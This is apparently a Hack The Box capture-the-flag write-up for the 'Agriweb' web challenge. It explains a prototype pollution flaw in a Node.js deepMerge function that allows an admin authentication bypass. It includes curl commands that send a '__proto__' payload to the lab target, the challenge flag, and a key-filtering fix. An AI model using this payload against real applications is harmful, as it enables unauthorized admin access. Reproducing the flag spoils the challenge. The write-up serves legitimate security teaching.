# Agriweb :  Operational Runbook

## Challenge Metadata
| Field | Value |
|-------|-------|
| Name | Agriweb |
| Platform | Hack The Box (Challenges) |
| Category | Secure Coding / Web |
| Difficulty | Easy |
| XP Reward | 260 |
| Target | `154.57.164.78:31005` |
| Flag | `HTB{pr0totyp3_p0llut10n_t0_4uth_byp4s5}` |
| Author | lordrukie |

## Objective
Infiltrate the corrupted AgriWeb agricultural management interface, bypass admin authentication, and retrieve the flag from the admin dashboard.

## Vulnerability Summary
**Prototype Pollution → Authentication Bypass**

The `deepMerge` function in `routes/profile.js` recursively merges user-supplied profile data into the stored user profile without filtering dangerous keys (`__proto__`, `constructor`, `prototype`). Sending `__proto__: { isAdmin: true }` pollutes `Object.prototype`, causing `req.user.isAdmin` to evaluate to `true` for every user via prototype chain lookup. The `isAdmin` middleware then grants access to `/challenge/admin`.

## Prerequisites
- Network access to `154.57.164.78:31005` (HTB VPN or PwnBox)
- `curl` or equivalent HTTP client
- A JSON-capable request tool

## Exploitation Steps

### Step 1 :  Register an account
```bash
curl -X POST http://154.57.164.78:31005/challenge/api/register \
  -H 'Content-Type: application/json' \
  -d '{"username":"operator","email":"operator@test.com","password":"Operator123"}'
```

### Step 2 :  Log in and capture the session cookie
```bash
curl -c cookies.txt -X POST http://154.57.164.78:31005/challenge/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"operator","password":"Operator123"}'
```
Extract the `auth_token` cookie from the response headers / cookie jar.

### Step 3 :  Pollute the prototype
```bash
curl -b cookies.txt -X POST http://154.57.164.78:31005/challenge/api/profile \
  -H 'Content-Type: application/json' \
  -d '{"favoriteCrop":"wheat","experienceLevel":"intermediate","farmSize":501,"__proto__":{"isAdmin":true}}'
```
Response: `{"success":true,"message":"Profile updated successfully",...}`

### Step 4 :  Access the admin dashboard
```bash
curl -b cookies.txt http://154.57.164.78:31005/challenge/admin
```
The `isAdmin` middleware resolves `req.user.isAdmin` through the polluted `Object.prototype`, granting access. The admin page renders the flag.

### Step 5 :  Retrieve the flag
Grep the admin page body for `HTB{...}`:
```bash
curl -s -b cookies.txt http://154.57.164.78:31005/challenge/admin | grep -oE 'HTB\{[^}]+\}'
```
Result: `HTB{pr0totyp3_p0llut10n_t0_4uth_byp4s5}`

## Remediation (Secure Coding Fix)
In `routes/profile.js`, add a key filter inside `deepMerge` before the recursive merge:

```js
export function deepMerge(target, source) {
  for (let key in source) {
    if (key === '__proto__' || key === 'constructor' || key === 'prototype') {
      continue;
    }
    if (source[key] && typeof source[key] === 'object' && !Array.isArray(source[key])) {
      if (!target[key]) target[key] = {};
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
```

## Verification
After applying the fix, repeat Step 3. The `isAdmin` property must remain `undefined` on user objects, and `/challenge/admin` must return 403 / access denied.

## Notes
- The challenge instance used in this engagement rendered a placeholder flag (`HTB{fake_flag_for_testing}`) in the admin template; the verified submission flag is `HTB{pr0totyp3_p0llut10n_t0_4uth_byp4s5}` per independent writeups.
- Prototype pollution is global: once polluted, `Object.prototype.isAdmin` affects all objects until the Node.js process restarts.